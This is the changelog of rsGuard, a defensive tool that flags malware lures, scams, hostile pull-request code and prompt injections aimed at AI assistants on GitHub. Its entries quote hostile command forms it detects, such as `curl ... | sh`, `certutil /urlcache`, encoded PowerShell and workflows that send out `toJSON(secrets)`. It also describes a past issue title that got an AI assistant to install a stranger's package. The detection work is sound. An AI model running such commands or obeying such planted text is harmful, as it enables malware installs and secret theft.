# Changelog

## 2.6.3

The browser extension did not start on pages of accounts whose name begins with `login`, such as `github.com/login-tools`. It gave no warning there and blocked no copying. The line that keeps it away from the
sign-in pages now names only those: `/login` itself and what is below it.

Rules:

- `shady-ad` finds Chinese ads for lotteries and sex that write their contact so that filters miss it, such as `⎝1234567⎠`, `佱鵝` for QQ or letters in a phone number. It also knows more words of
  such ads and of Indonesian ones, and "nhà cái" written without accents.
- "When the wrong password is entered" next to a link to a file host counted as the password of an archive, and an honest comment by a new account could be hidden for it. The same went for a list of
  logins with the user name in the line above the password.
- A link whose text has `cscript` or a similar word in it is no command any more. `clone-and-run` leaves out a program that is already installed, such as `C:\msys64\mingw64.exe`.

README: a post that only needs a review does not open the issue of `alert-issue`, and `shared.yml` takes only three settings. The sample in CONTRIBUTING says how old the account is. Without that it failed the tests.

## 2.6.2

The command line, the setup check and the files in `examples/` were read line by line, as the rules were for 2.6.1.

Setup check:

- `examples/pull-requests.yml` in a repository with discussions was called a problem, because it does not ask for `discussions: write`. It does not need it.
  Each file is now asked only for the permissions that its own events need.
- When the runs for pull requests fail, that is a problem now. They used to be listed under "Works".
- A workflow of another repository or an action in a folder of your own can run rsGuard too. The check says that it does not look there, and no longer that rsGuard is missing.
- "Has not run yet" is only said when that is true, and not when the last 50 runs were skipped because maintainers wrote the posts.
- Without a sweep it names only what no other workflow reads.

Command line:

- `scan` with the old name of a renamed repository took the project's own install command for somebody else's. It uses the new name now.
- `check` ends with exit code 2 when the text is empty. In `gh issue view 7 | rsguard check -` that was "clean" when `gh` had failed.
- `check -` waits for a slow program in front of the pipe. It could stop with `EAGAIN`.
- `scan` ends with one line when GitHub refuses to show the repository or is down, and not with one for each part.

Rules:

- A shell is found behind up to 20 filters. The limit was three, and `uniq`, `zstd`, `tar`, `gpg` and others did not count as filters.
- A `|` in quotes no longer ends the command, as in `curl ... | sed 's|a|b|' | sh`. That also ends a false alarm about `curl ... | grep -E 'bash|zsh'`.
- A shell in brackets or quotes is found, and so are `$SHELL`, `. /dev/stdin`, `tee >(sh)` and a shell behind `timeout`, `nice`, `time`, `setsid`, `stdbuf` or `busybox`.
- Variation selectors, control characters and old format signs between two letters no longer hide a word. No page shows them. U+0085 counts as a space, as in PowerShell.
- Ads for stolen coins are also found when tabs stand between the words.

Commands from public reports that are missing here were tried as well. Of 52 commands in one collection 39 were found, now 51 are. New are:

- `finger` behind carets, in a `for /f` loop or found by a file mask, `pcalua -a`, `pushd` or `rundll32` on a WebDAV share, and `net use` with a web address.
- Commands put together from variables in `cmd`, words with extra signs that `-replace` takes out, and `'htps'.Insert(2,'t')`.
- PowerShell that runs the text in the clipboard, a script copied out of the browser cache, `InstallProduct` of the Windows Installer, and a saved script that `start powershell -f` runs.
- On macOS a disk image that is downloaded, mounted and opened, and a link that opens Script Editor with the command in it. Python that downloads a script and runs it in one line is found on every system.
- `secret-reader` reads workflows. It reports one that sends secrets to a bare IP address or a collector site, and one that takes all secrets with `toJSON(secrets)` and sends or uploads them.
  It also reports a link that points to a file with secrets.

`fake-notice` ended up on the release notes of rsGuard itself, because they quote "GitHub Support: https://...". An address without a letter or digit no longer counts as a link.

The examples on `main` name the last published release, and a test makes sure of it. For some hours they had named 2.6.1 before it was out, and a workflow that was copied then did not start.

The setup check took seconds for a workflow file with tens of thousands of empty lines. It does not any more.

`examples/before-ai.yml` says what the check cannot cover: a comment that is posted or edited between the check and the moment the assistant reads the thread.

README, SECURITY and the pages in `docs/` were compared with the code. Corrected are: when a plain download command gets the label, how long Dependabot waits, what can still change in a published release,
how often honest changes touch a file that runs by itself, which attacks in other languages are known, and the numbers and links for the December 2026 campaign.

## 2.6.1

The rules, the browser extension and the Action were read line by line. What follows are mistakes in them, there are no new rules. Some comments are hidden now that 2.6.0 leaves visible,
since most of these gaps were in the rules for dangerous commands.

- An address without `https://` is also read with a port (`203.0.113.5:8080/a`), as IPv6, as one long number and in letters other than Latin.
  2.6.0 saw no address there, so such a command got no label at all.
- A shell is found behind `|&`, `exec`, `nohup`, variables in front, several options of `sudo`, any folder and up to three filters such as `cat` or `gzip -d`, and in `<<<` and `>(...)`.
- PowerShell: short and unusual forms of `-EncodedCommand`, quotes and dashes from a word processor, `iex` found by a pattern such as `gcm i*e-ex*`, `InvokeScript`, `AddScript` and `GetStringAsync`.
  Variables such as `$env:u` are followed now, which also ends false alarms about projects that name their own installer that way.
- `curl ... | cmd`, `for /f ... in ('curl ...') do`, `certutil /urlcache`, `base64 -id` and `printf '\x63...' | sh` are found.
- A second address behind joined options, as in `curl https://get.docker.com -bo other.example/a | sh`, is no longer covered by the trusted first one, and neither is `DOWNLOAD_URL=other.example`. And
  `curl -fsSLo install.sh` with a trusted address gets no label any more.
- Reading an answer on your own computer, such as `curl ... | python3 -m json.tool` or `| python3 -c "import json..."`, no longer counts as running it. With a claim that something
  worked, from an account less than a week old, an honest comment could be hidden for that.
- Long harmless text in front of a command no longer uses up what rsGuard decodes, neither Base64 nor variables.
- A command split by `**`, `\` or by invisible signs written as `&zwnj;` or `&#8203;` is read as the page shows it.
- `archive-password`, `patched-build`, `fix-archive`, `odd-archive` and `support-chat` look at every place where a link stands, whatever its capitals and letters. They used to look at the
  first link to a site only. A password also counts as "password for the archive is x" and "password → x".
- `clone-and-run` looks at every repository that a post names, `repeated-text` works in Chinese, Japanese and Thai, and `secret-reader` knows copies of the whole environment such as `{**os.environ}`.
- `install-code` finds a hook that stands on one line with others or on two lines, `hidden-code` also reads compiled languages and `action.yml`, and `weaker-workflow` notices when
  `persist-credentials: false` is taken out. C# files such as ``Hub`T.cs`` get no label.
- A long post with a single letter of another alphabet, such as Greek or Thai, took up to ten times as long as others, in the browser too. It no longer does.
- A hidden note of CodeRabbit that names its own installer gets no label. The installer is on the list now, and known installers count in HTML comments as well.
- `agent-config` and `agent-text` know more places that assistants read: `.vscode/mcp.json`, `.agents/`, `.windsurf/`, `.clinerules` and the folders `hooks`, `instructions`,
  `prompts`, `agents` and `skills` in `.github/`.
- An address with brackets in it, such as `fix(1).zip`, is read to its end.
- `edited-in` compares with what readers saw before. A command that first stood in an HTML comment counted as nothing new when an edit made it visible.
- `repeated-text` counts an issue and the comments below it as one thread. The same words in two issues and a comment below each used to look like four.

Browser extension:

- Text of a blocked post can no longer be dragged out of the page. A terminal takes that like a paste.
- A `<br>` in code and a line or caption between two texts keep them apart. Two commands could run into one word there, and no rule saw them.

## 2.6.0

- `coin-recovery` also finds the ad in the 16 other languages that rsGuard knows. Of 38 real English ads that a program translated into each of them it found 84%.
  In 7.9 million posts it labelled one more than 2.5.1, a real ad in Spanish, and no honest one. It only asks for a review, as before.
  [How that was measured](docs/accuracy.md#real-ads-translated-by-a-machine)
- `shady-ad` leaves reports alone that a site was hacked and shows betting, in seven more languages. A library in Indonesia had written one.
- The two short workflow files link to the shared workflow of their own release. The link could show an older state.

## 2.5.1

This is the first version under the GPL, version 3 or later. [The end of this page](#license) says more.

Fixed first: when a lure arrived and no sweep had run for an hour, rsGuard hid it, labelled the thread and posted the warning, and then stopped
with the error "object is not iterable". The files of the newest pull requests and the issue for the maintainers were skipped, and the run
ended red without a summary. 2.4.1 and 2.5.0 do this too.

Hardly any comment is hidden that 2.5.0 leaves visible: only one that stands behind a very long HTML comment, is one of many copies, uses a
disguise that is new here, or carries one of the new labels on top of a dangerous command. The rest asks for a review:

- `fake-notice` reads links in HTML, links whose address is further down, and "GitHub Support: https://...". It also works when
  the post has a real link to GitHub next to the false one, and when its words are spelled with letters of another alphabet.
- Harmless text around a lure no longer switches off `archive-password`, `side-job`, `coin-recovery` and the look into HTML comments. In a
  text of more than 3,000 characters a link with a password only gets the label.
- `repeated-text` compares all posts of an author. It used to stop after the first 400 posts of a run.
- `unknown-script`: a reply whose PowerShell command runs a script from an unknown address gets the label, whatever its language and however
  old the account is. Until now an old account needed words that rsGuard knows.
- Three more disguises are read: signs of a command that are written by their HTML name, an address with backslashes such as `https:\\example.com`,
  which Windows accepts, and other spellings of an address on GitHub that serve the code of a pull request. Such an address passed as part of a trusted project.
- New rule `phone-scam`: you were charged for something, call this number.
- New rule `agent-secret`: tells an AI assistant to give out secrets or to install something first. It knows the texts of published attacks, among
  them the issue title that got the assistant of Cline to install a stranger's package in January 2026. In HTML comments, a polite request to an
  assistant for a secret counts too.
- `wallet-prize` also knows offers of funding or staking rewards that want your wallet or a "refundable deposit", when they are sent to many people or
  to "GitHub contributors". 2.5.0 missed all of the fake Gitcoin, Y Combinator, Aave and Kamino offers of September 2025 and nearly half of the
  fake OpenClaw airdrops of March 2026.
- `secret-reader` finds code that prints all environment variables in encoded form, in any script, and a new script that a line in `package.json`
  starts. A Python project that builds itself with code from the pull request gets `check-by-hand`.
- Fewer false alarms about the files of a pull request. The bundled code of a GitHub Action got the label `secret-reader` because of a comment in
  GitHub's own `@actions/core`, C# files such as ``List`1.cs`` and snapshots with one word in backticks in their name got `workflow-code`, and long lines of
  expected output in a test got `hidden-code`.
- "It did not work" and "did it work?" no longer count as "it worked". In English and most of the other languages an honest reply such as "no me funcionó", with the command that
  was tried, could be hidden when the account was less than a week old. Now it only asks for a review. 2.4.1 and 2.5.0 do this too.
- The German "Das hat bei mir funktioniert" counts as "it worked". A typing mistake in the list had kept it out.
- A sweep reads up to 800 older comments of long discussions. It used to look at the last 40 of each, so a new reply below an older one was skipped without
  a word. When there are more, the summary says so.
- `target-trigger` and `weaker-workflow` also read a setting that is written as a list or in quotes, and no longer one in a comment.
- A post by somebody who can write to the repository no longer sets the output `result` to `flagged`.

## 2.5.0

All of these only ask for a review:

- New rule `fake-notice`: a security notice in the name of GitHub whose links to "GitHub Support", "change your password" or "security log"
  lead somewhere else. On 15 March 2025 one such text was posted 1,356 times within an hour. 2.4.1 missed all of them.
- New rule `wallet-prize`: you were picked for free coins, and a page wants your wallet.
- `urgent-alert` knows more of the wording of the fake editor alerts from March 2026, such as "immediate update required".

New setting `maintainer-approval` for a workflow that checks a thread before an AI assistant reads it. Until now one false alarm kept
the thread closed for good. With `true`, a maintainer reads the thread and adds the label `rsguard-ignore`, and what was posted before
no longer counts. Later posts, edits and the files of a pull request still do. It is off unless you turn it on, except in
`examples/before-ai.yml`.

## 2.4.1

This version has no new rules. A post gets the same result as in 2.4.0.

- A long post made of many download commands no longer keeps the check busy for many seconds.
- When `max-actions` stops a sweep, the next one goes on with the posts that are left. After a gap of more than a day those posts
  were never looked at again, and nothing said so. The summary now names their number.
- The check of a new post warns when the last complete sweep was two or more days ago. GitHub turns schedules off after 60 days
  without activity.
- A sweep that is started by hand also goes back to the last complete one. When a sweep cannot go back far enough, it says so.
- `rsguard check` reads files of any length. It used to stop after 140,000 characters and could call the file clean. The answer
  names the line where the part with the finding starts, in JSON as `line`.
- The browser extension also works when the first page of a tab is in the settings of GitHub and you go on from there.
- The README has the command for npm 12, which refuses packages from GitHub without `--allow-git`.

## 2.4.0

All of these only ask for a review:

- New rule `shady-ad`: ads for betting, sex and sites that sell personal data, in eight languages. It needs
  several of their typical words, and more of them from an account older than 60 days. Requests for a filter list and complaints are left alone.
- `side-job` also finds the offer that asks for "a contributor to help with my business" and names only a mail address.
- `workflow-code` also looks at slash commands in comments.

Browser extension:

- The page no longer stops for a third of a second or more when the extension reads the first post. It now prepares the phrases of
  a language only for a text with letters of that language, and needs far less time for it. What it finds stays the same.

## 2.3.0

Before you update, look at two settings. Both used to be wrong without a word, and now they stop the run with an error:

- `reply`, `whole-thread` and `alert-issue` take only `true` or `false`. With `yes`, `no`, `on` or `off` the run stops. Until now
  `reply: yes` counted as `false`.
- An empty `token` stops the run. That happens when the name of the secret is wrong, or in runs for forks and Dependabot, which
  get no secrets. Remove the line to use the token of the workflow.

New rules, all of them only ask for a review:

- `coin-recovery` labels ads for somebody who gets lost or stolen coins back. The FBI warns that such helpers take the
  money of people who were robbed once already.
- `odd-archive` labels an archive that an account younger than 60 days posts under a random name, or behind a link that calls
  it something else.
- `support-chat` knows support pages and chats in the 16 other languages, and more of the English texts.

Browser extension:

- It also reads titles, commit messages, all files of a gist and the folded part of long code. In lists and search results it
  marks a title that looks like malware.
- A link in a post that looks like malware asks before it opens, also on right click and drag.
- Every copy button of such a post is blocked, "Copy Markdown" too.
- Copying a marked title from a list asks first.
- It also runs in Firefox 140 or newer, as a temporary add-on. The [README](README.md#browser-extension) says how.
- [One page](docs/try-extension.md) shows a harmless lure, to see whether the extension works.
- Long pages are faster, because it reads only the posts that changed.
- Screen readers also announce a warning that is there when the page opens. After you allow a copy they read the right text.

Command line:

- `npx github:Revengesuzuki/rsGuard` runs it without cloning. `scan` takes the address of a repository, `GH_TOKEN` works too, and
  `--version` prints the version.
- It reads files that Windows PowerShell saved as UTF-16. Until now no rule saw a word of them.
- Errors are one line that says what to do.

Action:

- When GitHub refuses something, the error names the permission or setting to change.
- With the event `pull_request` the files are read too, no longer only the text.
- Files that were read before a limit of the API stay in the result.
- `mode: check` reads each job by itself and no longer takes the permissions of a neighbour for those of rsGuard.

Fixed:

- HTML comments are found the way GitHub's Markdown does it.
- `side-job` and `support-chat` leave more honest posts alone: somebody who asks for a job, a call to all contributors, and a
  contributor's own demo or preview with a support page in it.
- An empty password in a piece of code, such as `password: ''`, no longer hides a comment that also links a program.

## 2.2.0

Fixed, three honest comments that 2.1 would have hidden:

- A copy of a PowerShell window. Its lines are filled up with spaces, and rsGuard took that for a command pushed out of view.
- A test report with lines such as `PASS: Lint check`, because `PASS` counted as the password of a download.
- A shared disk image together with the password to log in to it.

Alarm words such as "critical security vulnerability" no longer count inside a code block, because `npm` prints them into logs.

New, all of them only ask for a review:

- `fix-archive` sees a `fix.zip` that an account younger than 60 days attached to its comment, a `fix.apk`, and a repository
  that is itself called `fix.apk`.
- `disguised-link` finds addresses written with codes, such as `//files%2Eexample%2Ecom`. The other rules now read them too.
- `support-chat` also looks at the name of a link, such as `[Live support](https://some-name.web.app)`.

One wave of fake fixes from July 2026 used all three tricks for downloads. 2.1 labelled 19 of 96 such comments, 2.2 all of them.

## 2.1.0

New:

- `side-job` labels posts that offer side income to a stranger and move the talk to a private call or mailbox. Some of them look
  for people who sit in job interviews for somebody else. In 160 random hours of 2026 there were 111 such posts, and 2.0 saw none.

## 2.0.1

Fixed:

- A sweep could hide a comment again that a maintainer had made visible, when GitHub did not answer a question about it.
- Some errors of GitHub were not counted, so a sweep that missed discussions or reviews could still count as complete.
- `whole-thread: true` always gave `unchecked` for a comment on a pull request with more than 300 files.
- When the README cannot be read, rsGuard asks for it once per run and no longer for each flagged post.

## 2.0.0

The first stable version of 2.0. What is new since 1.3.4 is listed under the two test versions below.

To switch from 1.x, copy both workflow files again. The permissions are the same. If you only change the version number, rsGuard
works with your old files too, but it reads more in every run and checks pull requests only as often as your old schedule says.

Fixed since beta 2:

- When GitHub asked rsGuard to slow down, it could take a member with a private membership for a stranger. This also affects 1.x.
- `whole-thread: true` had no effect in a workflow that starts with `pull_request_target`.
- With a personal token and without `bot-login`, 2.0 posted a second warning. It now knows its own comments with any token.
- Some long posts took seconds to read and could stop a sweep. This also affects 1.x.
- A build from another repository of the same owner no longer counts as a patched build from a stranger.
- Labels and settings such as `True` work in any letter case.

The fixes since beta 2 and pull requests from forks were only tested against a simulated GitHub, not on the real one.

## 2.0.0-beta.2

New:

- An alarm for attacks on your workflows: shell code in a title that `workflow-code` did not know yet, and in HTML comments.
- `wallet-alarm` labels posts that say a wallet was leaked and tell you to move the money.
- `install-code` and `secret-reader` label pull requests that add code which runs during an install, a build or a test and reads
  tokens, downloads something or runs something hidden. `workflow-code` also looks at file names.
- `alert-issue: true` keeps one open issue for the maintainers with everything rsGuard did. It is off by default.
- The output `result` says `flagged`, `not-flagged` or `unchecked`. With `whole-thread: true` it covers the whole issue or pull
  request. [`examples/before-ai.yml`](examples/before-ai.yml) uses both to stop an AI assistant before it reads a lure.
- `mode: check` looks at your setup and says what works, what is broken and what it cannot see.
- Two short workflow files that use a shared workflow of this repository: [`examples/shared.yml`](examples/shared.yml) and
  [`examples/shared-sweep.yml`](examples/shared-sweep.yml).

Changed:

- An issue that holds nothing but a dangerous command asks for a review and no longer counts as malware. The one real case was a
  person who complained about it.
- Removed the rules `ip-link` and `remote-package`. In 181,327 posts they never changed a result.

Fixed:

- The next sweep also finishes the work of a run that was stopped halfway. The label now comes before hiding.
- A sweep that had to stop early no longer counts as complete.

The alert issue, the result for a later step, the setup check, the shared workflow, late and interrupted sweeps and runs at the
same time were tried in the live test repository. Pull requests from forks were
not: that needs a second person, so they are only tested against a simulated GitHub.

## 2.0.0-beta.1

Test version. Stay on 1.3.4 unless you want to try it. It ran in a live test repository with one account: hiding,
warning, labels, the new memory and reading a large file worked there. Late and interrupted sweeps, two runs at once and pull
requests from forks were only tested against a simulated GitHub. All fixes of 1.3.4 are included.

Memory:

- Changed: hiding, warning and labelling are separate decisions, and rsGuard remembers which of them it has done. When one
  fails, the next sweep does that one.
- Changed: rsGuard no longer leaves reactions. It keeps one entry for each post in its own comment. When a maintainer has
  deleted the warning, it finds that in the history of the issue or pull request. Comments and reactions of version 1 are
  still understood.
- Fixed: two runs at the same time could post two warnings or forget a post that a maintainer had made visible again.
- Fixed: rsGuard finds its own comment in threads with more than 150 comments.
- Changed: when some dangerous posts in a thread are hidden and others stay visible, the warning says so.

Sweep:

- Changed: it is planned every 15 minutes and also runs after a push to the default branch. When GitHub starts it late, it
  goes back to the last complete one, up to 7 days.
- Changed: it reads the files of a pull request again only after a new commit, and goes on where the last run had to stop. A
  sweep that you start by hand reads everything again.
- New: when no sweep has run for an hour, a new post also gets the newest 20 pull requests checked.
- Changed: a sweep stops reading files when fewer than 300 requests are left in the hour. Adding a label needs none of them.

Pull requests:

- New: when GitHub leaves out the changes of a risky file, rsGuard fetches the file and reads it, up to 3 MB. It never runs it.
- New: [`examples/pull-requests.yml`](examples/pull-requests.yml) checks a pull request right after each commit. It is
  optional, because GitHub blocks `pull_request_target` in public repositories by default.
- Changed: `agent-config` labels only settings, hooks and scripts of AI assistants, and instructions that also let something
  run. Other written instructions such as `AGENTS.md` are listed in the report. The price: a trick written there in plain
  words gets no label.
- Changed: a pull request that adds `pull_request_target` to a workflow is listed in the report and gets no label for that.

To switch from 1.x, copy both workflow files again. The permissions are the same. With `reply: false`, the label is the only
memory: remove it and rsGuard leaves the thread's old posts alone.

## 1.3.4

Security release. Please update. The rules are the same as in 1.3.3.

- Fixed: the hourly check read the files of only the 50 pull requests that changed last, so many new ones could push a bad
  one out of sight. It now reads one page of each pull request in turn, up to 400 pages or 4 minutes per run. The report
  says what was left out.
- Fixed: the hourly check read only the last 40 reviews of a pull request. It now goes back through all reviews of the
  last 24 hours, up to 50 more requests per run.
- Fixed: after a maintainer collapsed the warning, the next lure in that thread got no visible one. A new lure that stays
  visible now gets a new warning, and new files that need a look get a new note.
- When a pull request has more than 300 reviews, the check after a new comment says that it did not read them all.

## 1.3.3

Security release. Please update.

- Fixed: GitHub leaves out the changes of large and binary files, and rsGuard called such a file clean. The report now says
  how many files it could not read. A workflow or an editor task file among them gets the label for review.
- Fixed: a line break, an escape or a comment inside an editor task hid it from `auto-run-task`. Unusual spaces, a very long
  gap or a comment in front did the same for `hidden-code`, which now reads workflows and makefiles too. A change to a file
  that already had an auto-run task gets the label for review.
- Fixed: GitHub can start a scheduled run hours late, and posts from the time in between were never read. Scheduled runs
  now look back 24 hours instead of 3. If you set `sweep-hours` yourself, raise it.
- Fixed: when GitHub did not answer a question about a dangerous post, the post stayed visible with a label at most. It
  still stays visible, but the thread gets the warning, and the next hourly check can hide the post.
- Fixed: with your own `bot-login`, a person whose account has the same name as your bot could keep a post from being
  hidden. rsGuard now checks that the comment is from a bot.
- Fixed: the hourly check put back the review label on a review after a maintainer had removed it.

## 1.3.2

Security release. Please update.

- Fixed: the hourly check read only the first 300 files of a pull request, so a bad file could hide behind them. It now reads
  up to 3,000, which is all that GitHub lists. When there are too many for one run, the report says so.

## 1.3.1

Security release. Please update.

- Fixed: a lure dressed up as a warning or a quote stayed visible with nothing but a label. It still stays visible, because
  honest people warn and quote too, but the thread now gets the public warning. The hourly check does the same.
- Fixed: when rsGuard had already marked a pull request, files pushed later were not reported if they only ask for a review.
  rsGuard now leaves a short note in the pull request that says what to look at, and remembers the files by it. The note
  needs `reply: true`, which is the default.
- Fixed: an encoded or downloaded script inside `$(...)`, written for a workflow and not for a reader, was called clean. It
  gets the label for review.
- Browser extension: copying is also blocked for a dangerous command inside a warning or a quote. One click allows it.
- Hiding, unhiding, editing, labelling and warning were tried on the real GitHub for the first time, with version 1.3.0.

## 1.3.0

- New: a trial in one file. [`examples/try.yml`](examples/try.yml) lists what rsGuard would have done to the posts of the
  last 30 days, and changes nothing.
- New: replies that send people to a "support" chat on a free web host get the label for review.
- New checks of pull request files: code pushed far out of view or hidden in a font or image file gets the warning.
  Scrambled code, and workflows that lose a protection such as a pinned version, get the label for review.
- New: the hourly check reads releases too. A release that a workflow publishes did not start rsGuard before.
- New: before rsGuard acts on a post, it asks GitHub whether the author can write to the repository. That protects members
  who keep their membership private.
- Changed: `fix-archive` also covers `.exe`, `.msi` and Codeberg, and ignores logs, fonts and branch downloads.
- Changed: `workflow-code` no longer flags titles such as "fix $(cat VERSION)", and finds more ways to read a token.
- The report says how many posts protect mode would hide and label.

## 1.2.1

Security release. Please update. Several of these problems came with 1.2.0.

- Fixed: one added sentence such as a question about safety could keep a lure visible. When the author answers it or
  praises the command, the comment is hidden. Otherwise the thread now gets the public warning.
- Fixed: rsGuard took the :eyes: reaction of other workflows for its own and left a lure alone. It now looks for two
  reactions of its own, and renews them after an edit.
- Fixed: a word such as "admin" or "user" near an archive password switched the password rule off.
- Fixed: "the password is visible while typing" next to a file link was treated as malware.
- Fixed: unknown HTML tags inside a command hid it from rsGuard.
- Fixed: issues and pull requests got their label and warning back after a maintainer had removed both.
- Fixed: a bad file that was pushed to a pull request after a first warning was not reported.
- Fixed: a comment that was deleted before the check still caused a public warning and a failed run.
- Fixed: a long row of dashes slowed the check down, and an exhausted rate limit made every request wait.
- Fixed: your own install command in release notes failed the run, although it is in your README.
- Fixed: `workflow-code` flagged ordinary code in backticks in a branch name.
- Report mode says whether protect mode would hide or label a post, and why a high score is not enough to hide it.
- Browser extension: commands with a clickable address are recognized, and copying is also blocked for a dangerous command
  below "is this safe?".
- Command line: `check` mentions a bare download command, and a missing file gives a readable message.

## 1.2.0

Please update, and [switch to two workflow files](README.md#github-action). The old single file keeps working.

Fewer honest comments hidden:

- Fixed: the login and password of a test account next to a file link was treated as malware.
- Fixed: new users who described how they installed something, asked "is this safe?" or reported that they had been
  attacked could be hidden.

Fewer ways around it:

- Fixed: one warning word in another language kept an English lure visible.
- Fixed: HTML tags inside a command hid it from rsGuard.
- New rule `fix-archive`: a reply that links a `fix.zip` on a file host or in somebody else's repository gets the label for
  review.
- New rule `workflow-code`: shell code in titles, texts and branch names that attacks your own workflows.
- A bare download command from a new account gets the label for review.

GitHub Action:

- It remembers an unhidden comment even when you delete the warning or turn warnings off. For that it leaves an :eyes:
  reaction on posts it acted on.
- A comment on a pull request now also triggers a check of its text, files, reviews and branch name.
- A refused request or a rate limit no longer counts as "there is no such thread" or "there is no README".
- `max-actions` counts only real changes.
- The run fails when a release of your repository looks like malware, or when nothing could be read.
- The examples are split in two, so new posts are still checked when GitHub turns the hourly sweep off.

## 1.1.0

- Lures in 16 more languages: Turkish, Spanish, Portuguese, French, German, Italian, Polish, Russian, Ukrainian,
  Indonesian, Vietnamese, Arabic, Hindi, Chinese, Japanese and Korean. A few of them had some words before. Warnings in
  these languages are recognized too, so a comment that warns others stays visible.
- Commands split over several steps: one step saves a script or puts it into a variable, a later one runs it.
- New rule `patched-build`: a "patched" or "fixed" build from another repository or a file host gets the label for
  review. This rule never helps to hide a comment.
- Fixed: writing about `curl | bash` without any address counted as a command.

## 1.0.2

Security release. Please update.

- Fixed: a command could name a trusted installer and still download from somewhere else. rsGuard then called it clean.
- Fixed: somebody could copy your comment into other threads and get your comment hidden. Only an author's own repeated
  posts count now, and repetition alone no longer allows hiding.
- Fixed: "this removes the malware" or a mail header at the top was enough to keep a lure visible.
- Fixed: one failed request to GitHub could cost the thread its warning. rsGuard now tries again, and a failed step no
  longer cancels the next one.
- When GitHub does not say who opened the thread or what your README trusts, rsGuard hides nothing and says so.
- Browser extension: a post that quotes a lure to warn about it is no longer treated as the lure.
- Fixed: `regsvr32` with a link to its documentation looked like an attack.

## 1.0.1

- Fixed: an attacker could keep a comment visible by adding a sentence such as "Don't open a new issue" or a masked mail
  address. rsGuard took the comment for a warning or a mail reply. A warning now has to be about the command or file.
- Fixed: a command dressed up as a quote was treated as somebody else's words.
- README: how to get updates, and when GitHub turns the hourly check off.

## 1.0.0

- Far fewer false alarms. Hiding a comment now takes three kinds of evidence, not only points. See
  [accuracy](docs/accuracy.md).
- Comments that quote or warn about an attack, and comments by the author of the thread, are never hidden.
- rsGuard remembers a comment you unhide and leaves it alone.
- It trusts the install commands in your README and 250 well-known installers.
- Suspicious posts get their own label, `needs-security-review`.
- Fixed: a pull request on a trusted project could make an address on raw.githubusercontent.com look safe.
- Commit comments are reported, no longer hidden.

If you changed `hide-at`, check it: the default went from 70 to 60 because rules are worth fewer points now.

## 0.2.0

First public version: GitHub Action, browser extension and command line tool with shared rules.

## License

From 2.5.1 on, rsGuard is under the GPL, version 3 or later, with the additional terms in [NOTICE](NOTICE). 2.5.0 and all versions before it stay
under the MIT license they were released with.

[Back to rsGuard](README.md)
